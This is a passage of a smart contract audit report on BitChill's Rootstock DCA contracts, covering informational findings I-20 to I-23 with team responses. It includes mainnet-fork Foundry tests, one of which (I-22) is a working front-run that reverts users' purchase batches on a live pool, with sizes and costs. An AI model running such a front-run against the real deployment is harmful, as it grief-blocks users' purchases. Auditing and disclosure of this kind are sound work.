We rate it Informational. It needs a compromised swapper key, a second allowlisted path on the same handler (each launch handler has one), and a Safe batch that combines the revocation with path calls. The key can only make a batched transaction revert; a `revokeSwapper` sent on its own always lands.

We are taking the second recommended option and keeping the code. PR #206 (`8cf01e68`) changes the runbook: `revokeSwapper` goes in a Safe transaction of its own, and `isSwapper(key)` must be false before any path call. `AUDIT_GUIDE.md` links to it.

# [I-20] `_protocolTransferShares` NatSpec still says the user is debited exactly the measured share delta

## Severity

Informational

## Location

`LendingHandler.sol#L265-L269`, `LendingHandler.sol#L80-L83`

Found in the mitigation review. The NatSpec was left unchanged by `01f82679` (PR #199), the fix for L-02; line references are at `93d1faf7`.

## Summary

The fix for L-02 makes `withdrawShares` forfeit a one-share remainder. The interface NatSpec, the event NatSpec and the LayerBank override were updated to say so. The `@dev` on the base hook `_protocolTransferShares` was not: it still says the base "debits the user exactly that" delta. When one share remains, the user's booked shares fall by the measured delta plus one.

## Description

```solidity
// src/LendingHandler.sol#L265-L269
/**
 * @dev Move up to `sharesAmount` receipt shares from this contract to `to`. The default suits a
 *      receipt token whose transfer amount is in share units; override when it is not. The base
 *      measures the receipt-share delta and debits the user exactly that.
 */
```

```solidity
// src/LendingHandler.sol#L80-L83, added by 01f82679
uint256 remainingShares = bookedShares - withdrawnShares;
// Forfeit one share of transfer-rounding dust so an exited route has no residual interest claim.
if (remainingShares == 1) remainingShares = 0;
_setUserShares(user, bookedShares, remainingShares);
```

`withdrawnShares` is the measured fall in the handler's receipt-share balance (`LendingHandler.sol#L77-L79`). If the transfer moves `bookedShares - 1`, the user's book goes from `bookedShares` to zero, which is the delta plus one. The interface states the two steps separately ("Debits the measured fall ... If exactly one share remains, it is forfeited", `ILendingHandler.sol#L106-L107`). The hook's `@dev` states only the first and calls it exact.

The same commit updated the other descriptions of this path in `src/`. Three of them:

- `ILendingHandler.sol#L106-L108`: "If exactly one share remains, it is forfeited and left unbooked in the handler".
- `ILendingHandler.sol#L44-L46`: "a one-share remainder is forfeited; a larger remainder stays booked. The forfeited share is not included in `shares`."
- `LayerBankHandler.sol#L105-L106`: "The shared base measures what moved and forfeits a one-share remainder, leaving it unbooked in the handler."

PR #199 lists the LayerBank edit under "Files beyond the spec" because "the `_protocolTransferShares` NatSpec and the README rounding note described the old remainder rule". The base hook's `@dev` is the one description in `src/` left with that rule. `git blame` shows `LendingHandler.sol#L266-L268` last changed in `787b8874`, before the fix.

## Impact

No on-chain effect. `_protocolTransferShares` is the hook a lending adapter overrides, and its `@dev` is what the base tells the adapter author about booking. An author who relies on "exactly" expects a transfer that leaves one share behind to keep that share booked to the user. The base forfeits it.

## Likelihood

Not applicable (documentation).

## Proof of concept

The repo's regression test for L-02 shows it. `test_exitForfeitsResidualShare_soBulkInterestSkipsImpairedRoute` (`test/unit/ResidualShareWithdrawAllInterestTest.t.sol#L83-L128`) warps to an index at which the transfer moves one share fewer than booked (`#L87-L94`). It then asserts that the user's booked shares are zero (`#L108`) while one share is still on the handler (`#L123`). The book fell by the measured delta plus one.

```solidity
FOUNDRY_PROFILE=ci SWAP_TYPE=mocSwaps LENDING_PROTOCOL=layerbank EXPECTED_LENDING_PROTOCOL=layerbank STABLECOIN_TYPE=DOC \
  forge test --match-test test_exitForfeitsResidualShare_soBulkInterestSkipsImpairedRoute -vv
```

```text
[PASS] test_exitForfeitsResidualShare_soBulkInterestSkipsImpairedRoute() (gas: 281794)
Suite result: ok. 1 passed; 0 failed; 0 skipped
```

## Recommendation

In `LendingHandler.sol#L267-L268`, replace "The base measures the receipt-share delta and debits the user exactly that." with "The base measures the receipt-share delta, debits the user that amount, and forfeits a one-share remainder."

## Team Response

Fixed.

Valid as Informational. Fixed with the recommended wording in PR #206 (`8cf01e68`).

# [I-21] A USDT0 block on SwapRouter02 stops purchases on all four Dex handlers with no allowlisted recovery

## Severity

Informational

## Location

`PurchaseUniswap.sol#L34`, `PurchaseUniswap.sol#L96`, `PurchaseUniswap.sol#L247`, `OperationsAdmin.sol#L84-L86`

## Summary

Every Dex handler swaps through one immutable router, and every launch Dex path moves USDT0 through it. If USDT0's issuer blocks SwapRouter02, purchases revert on the USDT0 and USDRIF handlers of both routes. The router cannot be changed and the pair cannot be given a new handler, and neither USDT0-free USDRIF path an owner could allowlist clears the launch price floor. Purchases stay stopped until new handlers are deployed on a new route index and users exit and re-enter.

## Description

`i_swapRouter` is set once in the constructor (`PurchaseUniswap.sol#L34`, `#L96`), and every purchase calls `i_swapRouter.exactInput` (`PurchaseUniswap.sol#L247`). The launch paths are USDT0 → WRBTC at fee 3000 (`script/DeployFinal.s.sol#L239-L241`) and USDRIF → USDT0 → WRBTC (`script/DeployFinal.s.sol#L276-L280`). On the USDT0 handlers the router pulls USDT0 with `transferFrom`; on the USDRIF path the router pays USDT0 out to the second pool.

USDT0 refuses a `transferFrom` whose `msg.sender` is blocked (`WithBlockedList.sol:24-27`, `TetherToken.sol:59-65`) and a transfer whose `from` is blocked (`TetherToken.sol:52`). With the router blocked, USDT0 purchases revert `STF` and USDRIF purchases revert `ST`, on the idle and LayerBank handlers alike.

The handler cannot be pointed at another router, and `assignHandler` refuses a pair that already has one (`OperationsAdmin.sol#L84-L86`). The owner can allowlist a USDT0-free USDRIF path (`setPurchasePathAllowed`, `PurchaseUniswap.sol#L132`), and the owner or a swapper can activate it (`setPurchasePath`, `#L148-L160`). Two candidates exist. USDRIF → rUSDT → WRBTC reverts `Too little received` at the launch 97% oracle floor on both fee pairs (500/3000 and 500/500) at block 9,417,899. USDRIF → USDT → WRBTC is the alternate path the owner excluded at launch because its first pool was empty; that pool, `0x69c4D1fCd58CbDd7f9857AC4F8D56A1Cc6B598FE`, still reports `liquidity()` 0 at the same block. USDT0 handlers have no path that avoids moving USDT0.

**Scope.** `AUDIT_GUIDE.md#L273-L275` assumes listed stablecoins and "the Uniswap router/pools" "remain correct and available". BitChill already provides for one issuer action against an address it depends on: R83 added `restoreSwapRouterApproval` (`PurchaseUniswap.sol#L188`) because "whether an allowance survives is the token issuer's decision, not BitChill's" (`docs/relaunch/R83-standing-spender-approvals.md#L198-L201`). A block on the router has no equivalent.

## Attack path

1. Alice (USDT0) and Bob (USDRIF) hold schedules on the idle Dex routes, Carol (USDT0) and Dave (USDRIF) on the LayerBank Dex routes. All four purchases fill.
2. USDT0's owner adds SwapRouter02 to its blocked list.
3. The swapper's batch for each schedule reverts: `STF` on the two USDT0 handlers, `ST` on the two USDRIF handlers.
4. The owner allowlists USDRIF → rUSDT → WRBTC on the USDRIF idle handler and the swapper activates it. Bob's batch reverts `Too little received` at the 97% floor, on both fee pairs.
5. `assignHandler` refuses a second handler for the pair. Alice and Bob delete their schedules and get their full deposits back.

## Impact

Purchases stop on the four Dex handlers (USDT0 and USDRIF, idle and LayerBank). Exits do not touch the router and keep working (tested on both idle handlers), so no principal is lost. Recovery is the guide's path for a defective immutable handler, "a new route index plus manual user exit/re-entry" (`AUDIT_GUIDE.md#L268-L269`), which every Dex user has to perform themselves.

## Likelihood

Low. It needs USDT0's issuer to block SwapRouter02 itself.

## Proof of concept

Save `Usdt0RouterBlockFork.t.sol` (below) under `test/usdt0fork/`, next to `Usdt0ForkBase.sol` from L-03. It runs only against a Rootstock mainnet fork; without `--fork-url`, `setUp` skips it. Run with forge 1.7.1, the version the repo's CI pins (`audit-reference/github/workflows/test.yml#L33`); the printed output, gas included, is from that version. forge 1.8.5 stops against `public-node.rsk.co` with `-32603 Internal server error` before any test runs.

```solidity
FOUNDRY_OPTIMIZER=false SWAP_TYPE=dexSwaps LENDING_PROTOCOL=layerbank EXPECTED_LENDING_PROTOCOL=layerbank STABLECOIN_TYPE=USDT0 \
  forge test --match-contract Usdt0RouterBlockForkTest \
  --fork-url https://public-node.rsk.co --fork-block-number 9417899 -j 1 -vv
```

```text
[PASS] test_routerBlocked_allFourDexHandlersStopBuying_exitsWork() (gas: 3651345)
  USDT0 idle revert: STF
  USDRIF idle revert: ST
  USDT0 LayerBank revert: STF
  USDRIF LayerBank revert: ST
[PASS] test_routerBlocked_usdt0FreeUsdrifPathRevertsAtFloor() (gas: 2843162)
  fees 500 3000
    reverted: Too little received
  fees 500 500
    reverted: Too little received
Suite result: ok. 2 passed; 0 failed; 0 skipped
```

**test/usdt0fork/Usdt0RouterBlockFork.t.sol**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

import {console2} from "forge-std/Test.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {PurchaseUniswap} from "../../src/PurchaseUniswap.sol";
import {IPurchaseUniswap} from "../../src/interfaces/IPurchaseUniswap.sol";
import {IOperationsAdmin} from "../../src/interfaces/IOperationsAdmin.sol";
import {Usdt0ForkBase} from "./Usdt0ForkBase.sol";

/**
 * Live-fork tests: a USDT0 block on SwapRouter02 stops purchases on all four Dex handlers of the launch
 * deployment, and the USDT0-free USDRIF path an owner could allowlist does not clear the launch floor.
 * Production DeployFinal stack, live tokens, router, pools and MoC oracle, block 9417899.
 */
contract Usdt0RouterBlockForkTest is Usdt0ForkBase {
    uint256 internal constant DEP = 1_000e6;
    uint256 internal constant BUY = 100e6;
    uint256 internal constant DEP_RIF = 1_000e18;
    uint256 internal constant BUY_RIF = 100e18;
    address internal constant RUSDT = 0xef213441A85dF4d7ACbDaE0Cf78004e1E486bB96;

    function test_routerBlocked_allFourDexHandlersStopBuying_exitsWork() public {
        address dave = makeAddr("dave");
        _fund(USDT0, alice, DEP);
        _fund(USDRIF, bob, DEP_RIF);
        _fund(USDT0, carol, DEP);
        _fund(USDRIF, dave, DEP_RIF);
        uint64 a = _create(alice, USDT0, IDLE, DEP, BUY);
        uint64 b = _create(bob, USDRIF, IDLE, DEP_RIF, BUY_RIF);
        uint64 c = _create(carol, USDT0, LB, DEP, BUY);
        uint64 d = _create(dave, USDRIF, LB, DEP_RIF, BUY_RIF);

        // Causality: all four buys work unblocked.
        uint256 snap = vm.snapshot();
        _batch(USDT0, IDLE, _ids(a));
        _batch(USDRIF, IDLE, _ids(b));
        _batch(USDT0, LB, _ids(c));
        _batch(USDRIF, LB, _ids(d));
        vm.revertTo(snap);

        _block(ROUTER);
        (bool ok, string memory why) = _tryBatch(USDT0, IDLE, _ids(a));
        assertFalse(ok, "USDT0 idle buy must revert");
        console2.log("USDT0 idle revert:", why);
        (ok, why) = _tryBatch(USDRIF, IDLE, _ids(b));
        assertFalse(ok, "USDRIF idle buy through the USDT0 hop must revert");
        console2.log("USDRIF idle revert:", why);
        (ok, why) = _tryBatch(USDT0, LB, _ids(c));
        assertFalse(ok, "USDT0 LayerBank buy must revert");
        console2.log("USDT0 LayerBank revert:", why);
        (ok, why) = _tryBatch(USDRIF, LB, _ids(d));
        assertFalse(ok, "USDRIF LayerBank buy through the USDT0 hop must revert");
        console2.log("USDRIF LayerBank revert:", why);

        // Exits still work.
        vm.prank(alice);
        dcaManager.deleteDcaSchedule(USDT0, a, 0);
        assertEq(IERC20(USDT0).balanceOf(alice), DEP, "alice exits");
        vm.prank(bob);
        dcaManager.deleteDcaSchedule(USDRIF, b, 0);
        assertEq(IERC20(USDRIF).balanceOf(bob), DEP_RIF, "bob exits");

        // The router is fixed at deploy, and the pair cannot be given another handler.
        assertEq(address(PurchaseUniswap(payable(usdt0Idle)).i_swapRouter()), ROUTER, "router fixed at deploy");
        vm.expectRevert(
            abi.encodeWithSelector(IOperationsAdmin.OperationsAdmin__HandlerAlreadyAssigned.selector, USDT0, IDLE)
        );
        opsAdmin.assignHandler(USDT0, IDLE, address(dcaManager));
    }

    /// With the router blocked, the owner allowlists and the swapper activates USDRIF -> rUSDT -> WRBTC, which
    /// moves no USDT0. Both fee pairs revert at the launch 97% oracle floor.
    function test_routerBlocked_usdt0FreeUsdrifPathRevertsAtFloor() public {
        _fund(USDRIF, bob, DEP_RIF);
        uint64 b = _create(bob, USDRIF, IDLE, DEP_RIF, BUY_RIF);
        _block(ROUTER);

        address[] memory mid = new address[](1);
        mid[0] = RUSDT;
        uint24[2][2] memory combos = [[uint24(500), uint24(3000)], [uint24(500), uint24(500)]];
        for (uint256 i; i < 2; ++i) {
            uint256 snap = vm.snapshot();
            uint24[] memory fees = new uint24[](2);
            fees[0] = combos[i][0];
            fees[1] = combos[i][1];
            IPurchaseUniswap(usdrifIdle).setPurchasePathAllowed(mid, fees, true); // owner (this test)
            vm.prank(swapper);
            IPurchaseUniswap(usdrifIdle).setPurchasePath(mid, fees);
            (bool ok, string memory why) = _tryBatch(USDRIF, IDLE, _ids(b));
            console2.log("fees", fees[0], fees[1]);
            console2.log("  reverted:", why);
            assertFalse(ok, "USDT0-free path must not clear the floor");
            assertEq(why, "Too little received", "reverted at the router's minimum-out check");
            vm.revertTo(snap);
        }
    }
}
```

## Recommendation

No in-contract change keeps USDT0 away from the router: every launch Dex path moves USDT0 through it. Making the router owner-replaceable would move each handler's standing approval to an owner-chosen contract, which gives governance the path around signer-only withdrawals that `docs/relaunch/IMPLEMENTATION_ORDER.md#L1603` rejects. State in `AUDIT_GUIDE.md`, next to `#L268-L269`, that a USDT0 block on SwapRouter02 stops all four Dex handlers, that no allowlisted USDT0-free path clears the floor at launch, and that recovery is a new route index with manual exit and re-entry.

## Team Response

Acknowledged.

Acknowledged as Informational under the external assumptions in `AUDIT_GUIDE.md` ("the Uniswap router/pools … remain correct and available"). A USDT0 block on the canonical SwapRouter02 would be a market-wide event. Exits do not touch the router, and the recovery path for a defective immutable handler, a new route index with user exit and re-entry, is already documented. We agree that making the router replaceable would open a governance path around signer-only withdrawals, so we will not do it.

Documented in `2164e5ad` (PR #198). `AUDIT_GUIDE.md` states the router dependency next to the recovery path for a defective immutable handler. The router stays immutable.

# [I-22] Any account can revert a Dex purchase batch by moving the USDT0/WRBTC pool just before it lands

## Severity

Informational

## Location

`PurchaseUniswap.sol#L231-L237`, `PurchaseUniswap.sol#L270-L279`, `DcaManager.sol#L384-L396`, `DcaManager.sol#L521`

## Summary

A Dex batch makes one swap on the public USDT0/WRBTC 0.30% pool, and the router reverts if the output is below the larger of the swapper's quoted minimum and the 97% oracle floor. An account with no role that swaps USDT0 for WRBTC on that pool just before the batch is included pushes the output under that bound, so no row in the batch buys. The USDRIF Dex handlers route their second hop through the same pool (`script/DeployFinal.s.sol#L277`); their front-run size was not measured. At block 9,417,899 a 2,500 USDT0 front-run reverts a 500 USDT0 batch quoted with a 0.5% tolerance, and swapping back costs the account 14.95 USDT0.

## Description

`_purchaseRbtc` gives the router the stricter of the two bounds (`PurchaseUniswap.sol#L231-L237`):

```solidity
    function _purchaseRbtc(uint256 stablecoinAmount, uint256 minRbtcOut) internal override returns (uint256 amountOut) {
        uint256 amountOutLowerBound = _getAmountOutLowerBound(stablecoinAmount);
        uint256 amountOutMinimum = minRbtcOut > amountOutLowerBound ? minRbtcOut : amountOutLowerBound;

        IUniswapV3SwapRouter.ExactInputParams memory params = IUniswapV3SwapRouter.ExactInputParams({
            path: s_swapPath, recipient: address(this), amountIn: stablecoinAmount, amountOutMinimum: amountOutMinimum
        });
```

`minRbtcOut` is the bot's quote less its tolerance, scaled to the input the batch retrieves (`PurchaseRbtc.sol#L63-L64`), and `amountOutLowerBound` is 97% of the MoC oracle value of that input (`PurchaseUniswap.sol#L270-L279`). Both are fixed before the swap. The fill depends on the pool price when the transaction is included. Any account can change that price after the bot quotes and before the batch is included, by sending a swap with a higher gas price once it sees the batch pending. BitChill's Dex review records that Rootstock's "public mempool make[s] sandwiching possible but not routine" (`docs/relaunch/R43-dex-path-review.md#L127-L129`). The bot quotes after the protected window is on-chain (`docs/relaunch/R66-batch-row-front-running.md#L30-L33`), so a move before the quote is priced into it. The account swaps back afterwards, and the round trip costs it the pool fee on both legs.

`DcaManager` runs the whole batch in one call (`DcaManager.sol#L384-L396`, `#L521`), so one failed swap reverts every row. The bot sets a positive quoted minimum with a configured tolerance (`AUDIT_GUIDE.md#L123-L125`); the guide gives no value. At 0.5%, the `rsk-uniswap-pools` default that `docs/relaunch/R51-per-batch-min-rbtc-out.md#L226-L228` mentions, a 2,500 USDT0 front-run reverts the batch. A tighter tolerance needs a smaller one. With `minRbtcOut = 0` only the oracle floor binds, and a 10,000 USDT0 front-run trips it for 59.48 USDT0. R56 chose the 97% floor so that "a healthy batch never reverts on the floor" under pool movement between quote and inclusion (`docs/relaunch/R56-dex-oracle-floor-is-safety-check.md#L98-L100`); a 10,000 USDT0 move makes it revert. The account needs no role and takes no position in BitChill.

Earlier reviews closed batch reverts caused by draining venue liquidity, borrowing out a LayerBank reserve or shrinking MoC free DOC, because "external illiquidity is a listed assumption" (`AUDIT_GUIDE.md#L273-L275`). Here the pool is liquid and live, and the account sets its price for one block. R19 and R66 accept a schedule owner reverting a batch through their own row (`docs/relaunch/R19-schedule-pause.md#L79-L82`, `docs/relaunch/R66-batch-row-front-running.md#L13-L16`), and the protected window removes that trigger. This account holds no schedule, and the window does not stop a swap on a public pool. `AUDIT_GUIDE.md#L255` accepts that a bad row reverts its handler batch; here every row is valid. A pool move between window activation and the bot's quote is mitigated by rejecting a quote more than the normal tolerance below the oracle; a move after the quote, which reverts the batch, is not covered by that.

## Attack path

1. Five users each hold a 500 USDT0 schedule that buys 100 USDT0 a week on the USDT0 idle Dex route.
2. The bot quotes the 500 USDT0 batch and sends it with a minimum 0.5% below the quote.
3. Before the batch is included, an account swaps 2,500 USDT0 for WRBTC on the USDT0/WRBTC pool.
4. The batch reverts `Too little received`. No schedule is debited and none is credited.
5. The account swaps its WRBTC back to USDT0 and is out 14.95 USDT0.
6. The bot quotes again and the retry fills, unless the account repeats steps 3 to 5 for it.

## Impact

No funds are lost: every schedule keeps its balance and nothing is credited (asserted in the PoC). Each denied attempt delays the purchase of every schedule in the batch, and of every other handler batch in a `batchBuyRbtcAcrossHandlers` call that contains it (`AUDIT_GUIDE.md#L255`). After the account swaps back, a fresh quote fills again (`test_retryAfterBackRunFills`), so each retry needs a new front-run. On-chain, a purchase that lands later still counts for its period (`AUDIT_GUIDE.md#L229-L231`), and a schedule misses a purchase only if nothing lands before its next due slot, at least seven days later at the launch `MIN_PURCHASE_PERIOD` (`script/Constants.sol#L12`). The bot runs weekly and retries within the due UTC day (`AUDIT_GUIDE.md#L242`, `#L308`). If the account front-runs every retry that day, the next weekly run consumes both slots, and each schedule in the batch misses one purchase. Its stablecoin stays in the schedule and its lifetime extends by one period (`AUDIT_GUIDE.md#L229-L230`). The account gains nothing, so this is griefing paid for per blocked retry.

## Likelihood

Low. The front-run needs no role and costs 14.95 USDT0 per blocked attempt at a 0.5% tolerance, and it brings the account no profit. To make a schedule miss a purchase, it must block every retry the bot sends on the due UTC day (`AUDIT_GUIDE.md#L242`, `#L308`).

## Proof of concept

Save `Usdt0DexBatchFrontRunFork.t.sol` (below) under `test/usdt0fork/`, next to `Usdt0ForkBase.sol` from L-03. It uses the production `DeployFinal` stack, the live SwapRouter02 and the live USDT0/WRBTC pool. It runs only against a Rootstock mainnet fork; without `--fork-url`, `setUp` skips it. Run with forge 1.7.1, the version the repo's CI pins (`audit-reference/github/workflows/test.yml#L33`); the printed output, gas included, is from that version. forge 1.8.5 stops against `public-node.rsk.co` with `-32603 Internal server error` before any test runs.

```solidity
FOUNDRY_OPTIMIZER=false SWAP_TYPE=dexSwaps LENDING_PROTOCOL=layerbank EXPECTED_LENDING_PROTOCOL=layerbank STABLECOIN_TYPE=USDT0 \
  forge test --match-contract Usdt0DexBatchFrontRunForkTest \
  --fork-url https://public-node.rsk.co --fork-block-number 9417899 -j 1 -vv
```

```text
[PASS] test_batchFillsWithoutFrontRun() (gas: 778135)
[PASS] test_frontRunRevertsFloorOnlyBatch() (gas: 5355933)
  oracle-floor-only batch (minRbtcOut = 0), 5 rows x 100 USDT0
    front-run that reverts it (USDT0, 6 dp): 10000000000
    attacker round-trip cost   (USDT0, 6 dp): 59477382
[PASS] test_frontRunRevertsQuotedBatch() (gas: 4290469)
  quoted-minimum batch (0.5% tolerance), 5 rows x 100 USDT0
    front-run that reverts it (USDT0, 6 dp): 2500000000
    attacker round-trip cost   (USDT0, 6 dp): 14950165
[PASS] test_retryAfterBackRunFills() (gas: 1482719)
Suite result: ok. 4 passed; 0 failed; 0 skipped
```

Each reverted batch fails with the router's `Too little received`, and the test asserts that all five schedules keep their 500 USDT0 and have no rBTC credited. Sizes are the smallest step of a fixed ladder that reverts the batch (1,000 USDT0 does not), so the costs are upper bounds. They assume the account's back-run lands before any arbitrage of its move.

**test/usdt0fork/Usdt0DexBatchFrontRunFork.t.sol**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

import {console2} from "forge-std/Test.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {IDcaManager} from "../../src/interfaces/IDcaManager.sol";
import {IPurchaseRbtc} from "../../src/interfaces/IPurchaseRbtc.sol";
import {IPurchaseUniswap} from "../../src/interfaces/IPurchaseUniswap.sol";
import {IUniswapV3SwapRouter} from "../../src/interfaces/IUniswapV3SwapRouter.sol";
import {Usdt0ForkBase} from "./Usdt0ForkBase.sol";

/**
 * Live-fork test: an account with no role swaps on the public USDT0/WRBTC pool in front of a swapper's Dex
 * batch. The batch's output bound fails, every row in it reverts, and the account swaps back afterwards.
 * Production DeployFinal stack (USDT0 idle Dex route), live SwapRouter02 and pool, block 9417899.
 */
contract Usdt0DexBatchFrontRunForkTest is Usdt0ForkBase {
    uint24 internal constant FEE_TIER = 3000;
    uint256 internal constant USERS = 5;
    uint256 internal constant DEPOSIT = 500e6;
    uint256 internal constant PURCHASE = 100e6;
    uint256 internal constant GROSS = USERS * PURCHASE;
    /// Bot policy: positive quoted minimum with a configured tolerance (AUDIT_GUIDE.md#L123-L125). 0.5% here.
    uint256 internal constant TOLERANCE_BPS = 50;

    address internal attacker = makeAddr("attacker");
    address[] internal buyers;
    uint64[] internal ids;

    function setUp() public override {
        super.setUp();
        if (block.chainid != 30) return;
        // The USDT0 idle handler swaps through the single 0.30% USDT0/WRBTC pool.
        assertEq(
            keccak256(IPurchaseUniswap(usdt0Idle).getSwapPath()),
            keccak256(abi.encodePacked(USDT0, FEE_TIER, WRBTC)),
            "production USDT0 path"
        );
        for (uint256 i; i < USERS; ++i) {
            address u = makeAddr(string.concat("buyer", vm.toString(i)));
            _fund(USDT0, u, DEPOSIT);
            ids.push(_create(u, USDT0, IDLE, DEPOSIT, PURCHASE));
            buyers.push(u);
        }
    }

    function _swap(address from, address tokenIn, address tokenOut, uint256 amountIn) internal returns (uint256 out) {
        vm.startPrank(from);
        IERC20(tokenIn).approve(ROUTER, amountIn);
        out = IUniswapV3SwapRouter(ROUTER).exactInput(
            IUniswapV3SwapRouter.ExactInputParams({
                path: abi.encodePacked(tokenIn, FEE_TIER, tokenOut),
                recipient: from,
                amountIn: amountIn,
                amountOutMinimum: 0
            })
        );
        vm.stopPrank();
    }

    /// The bot's quote: what the batch's gross input buys now, measured by a real swap that is rolled back.
    function _quote() internal returns (uint256 out) {
        uint256 snap = vm.snapshot();
        address q = makeAddr("quoter");
        _fund(USDT0, q, GROSS);
        out = _swap(q, USDT0, WRBTC, GROSS);
        vm.revertTo(snap);
    }

    function _tryBatch(uint256 minRbtcOut, uint256 quotedIn) internal returns (bool ok, string memory why) {
        IDcaManager.Batch memory b = IDcaManager.Batch({
            scheduleIds: ids, token: USDT0, routeIndex: IDLE, minRbtcOut: minRbtcOut, quotedStablecoinIn: quotedIn
        });
        vm.prank(swapper);
        bytes memory ret;
        (ok, ret) = address(dcaManager).call(abi.encodeCall(IDcaManager.batchBuyRbtc, (b)));
        why = ok ? "" : _reason(ret);
    }

    function _assertNoRowBought() internal {
        for (uint256 i; i < USERS; ++i) {
            assertEq(_tokenBalance(USDT0, ids[i]), DEPOSIT, "row spent");
            assertEq(IPurchaseRbtc(usdt0Idle).getAccumulatedRbtcBalance(buyers[i]), 0, "row credited");
        }
    }

    /// Smallest front-run on a fixed ladder that reverts the batch. Returns its size and the round-trip cost.
    function _ladder(uint256 minRbtcOut, uint256 quotedIn) internal returns (uint256 size, uint256 cost) {
        uint256[9] memory steps =
            [uint256(50e6), 100e6, 250e6, 500e6, 1_000e6, 2_500e6, 5_000e6, 10_000e6, 20_000e6];
        for (uint256 k; k < steps.length; ++k) {
            uint256 snap = vm.snapshot();
            _fund(USDT0, attacker, steps[k]);
            uint256 bought = _swap(attacker, USDT0, WRBTC, steps[k]); // front-run
            (bool ok, string memory why) = _tryBatch(minRbtcOut, quotedIn);
            if (!ok) {
                assertEq(why, "Too little received", "batch reverted for another reason");
                _assertNoRowBought();
                uint256 back = _swap(attacker, WRBTC, USDT0, bought); // back-run
                (size, cost) = (steps[k], steps[k] - back);
                vm.revertTo(snap);
                return (size, cost);
            }
            vm.revertTo(snap);
        }
    }

    function test_batchFillsWithoutFrontRun() public {
        uint256 minOut = _quote() * (10_000 - TOLERANCE_BPS) / 10_000;
        (bool ok, string memory why) = _tryBatch(minOut, GROSS);
        assertTrue(ok, why);
        for (uint256 i; i < USERS; ++i) {
            assertEq(_tokenBalance(USDT0, ids[i]), DEPOSIT - PURCHASE, "row not spent");
            assertGt(IPurchaseRbtc(usdt0Idle).getAccumulatedRbtcBalance(buyers[i]), 0, "row not credited");
        }
    }

    /// Bot policy batch: quoted minimum with 0.5% tolerance.
    function test_frontRunRevertsQuotedBatch() public {
        uint256 minOut = _quote() * (10_000 - TOLERANCE_BPS) / 10_000;
        (uint256 size, uint256 cost) = _ladder(minOut, GROSS);
        assertGt(size, 0, "no front-run on the ladder reverted the batch");
        console2.log("quoted-minimum batch (0.5% tolerance), 5 rows x 100 USDT0");
        console2.log("  front-run that reverts it (USDT0, 6 dp):", size);
        console2.log("  attacker round-trip cost   (USDT0, 6 dp):", cost);
    }

    /// Zero caller minimum: only the handler's 97% oracle floor binds.
    function test_frontRunRevertsFloorOnlyBatch() public {
        (uint256 size, uint256 cost) = _ladder(0, 0);
        assertGt(size, 0, "no front-run on the ladder tripped the oracle floor");
        console2.log("oracle-floor-only batch (minRbtcOut = 0), 5 rows x 100 USDT0");
        console2.log("  front-run that reverts it (USDT0, 6 dp):", size);
        console2.log("  attacker round-trip cost   (USDT0, 6 dp):", cost);
    }

    /// The denial lasts one attempt: after the back-run, a fresh quote fills. Each retry needs a new front-run.
    function test_retryAfterBackRunFills() public {
        uint256 minOut = _quote() * (10_000 - TOLERANCE_BPS) / 10_000;
        _fund(USDT0, attacker, 2_500e6);
        uint256 bought = _swap(attacker, USDT0, WRBTC, 2_500e6);
        (bool ok,) = _tryBatch(minOut, GROSS);
        assertFalse(ok, "front-run should revert the batch");
        _swap(attacker, WRBTC, USDT0, bought);
        uint256 retryMin = _quote() * (10_000 - TOLERANCE_BPS) / 10_000;
        (ok,) = _tryBatch(retryMin, GROSS);
        assertTrue(ok, "retry after the back-run should fill");
    }
}
```

## Recommendation

No contract change removes the purchase's dependence on the pool price at inclusion. In the bot (swapper-bot#23 already tracks the related follow-ups): after a `Too little received` revert, requote and resend the Dex batch on its own through `batchBuyRbtc`, as R42 provides for a failed grouped call (`docs/relaunch/R42-swapper-batcher.md#L51-L53`). Keep retrying a schedule that has not bought on the days after its due day, because a later purchase in the same period still counts (`AUDIT_GUIDE.md#L229-L231`). Alert when the same batch reverts repeatedly. In `AUDIT_GUIDE.md`, next to `#L255`, state that any pool participant can revert a Dex batch for the cost of a round trip.

## Team Response

Acknowledged. Every swap on a public pool depends on the pool price at inclusion, and Rootstock Dex liquidity is thin. We accept the consequence: one successful interference can prevent that run's purchases. No funds move and each schedule keeps its balance. Whether a schedule buys later depends on its cadence and the execution policy. The account gains nothing and pays a round trip for each blocked attempt. We consider it Informational.

Documented in `2164e5ad` (PR #198). `AUDIT_GUIDE.md` says that any account can move a thin pool past the batch's minimum output just before inclusion and revert it, with no funds moving and each schedule keeping its balance.

# [I-23] Handlers are checked only shallowly when built and assigned

## Severity

Informational

## Location

`OperationsAdmin.sol#L89-L98`, `DcaManager.sol#L353-L365`, `PurchaseMoc.sol#L29-L33`, `PurchaseUniswap.sol#L86-L120`

## Description

`assignHandler` never checks that a handler can buy rBTC, so a token-only handler passes, and every `withdrawAllAccumulatedRbtc` naming its pair reverts and pays nothing on the good pairs. Leaving it out pays 100%. The constructors store `mocProxy`, `swapRouter` and `wrbtc` with no code check, so a pair wired to an EOA or inert contract never buys. Principal always exits. This needs an owner or deployer mistake.

## Recommendation

Require `IPurchaseRbtc` via ERC-165 in `assignHandler`, and check venue code:

```diff
+    if (mocProxy.code.length == 0) revert PurchaseMoc__InvalidMocProxy();
     i_mocProxy = IMocProxy(mocProxy);
```

## Proof of concept

`test_I03_tokenOnlyHandlerBlocksClaim`, `test_I03_venueAddressesNotChecked`, from the researcher's Foundry file `test/audit/Informational.t.sol`, run on a Rootstock fork at block 9418778 (`forge test --match-path test/audit/Informational.t.sol --fork-url "$RSK_MAINNET_RPC_URL" --fork-block-number 9418778`). The file's shared set-up and mocks are not repeated here.

**test/audit/Informational.t.sol**

```solidity
// I-23: a token-only pair blocks every multi-pair claim naming it
function test_I03_tokenOnlyHandlerBlocksClaim() public {
    IdleDocHandlerMoc good = _mocIdle();
    _assign(DOC, 0, address(good));
    ops.registerRoute(10, false);
    _assign(DOC, 10, address(new TokenOnlyHandler(address(dca), DOC)));
    uint64 badId = _create(alice, DOC, 1_000 ether, 100 ether, 10);
    _ok(_b(DOC, 0, _ids(_create(alice, DOC, 1_000 ether, 100 ether, 0)), 0, 0));
    uint256 c = good.getAccumulatedRbtcBalance(alice);
    assertGt(c, 0);
    uint256 r0 = alice.balance;

    uint256 s = vm.snapshot();
    ops.registerRoute(11, false);
    _assign(DOC, 11, address(_mocIdle()));
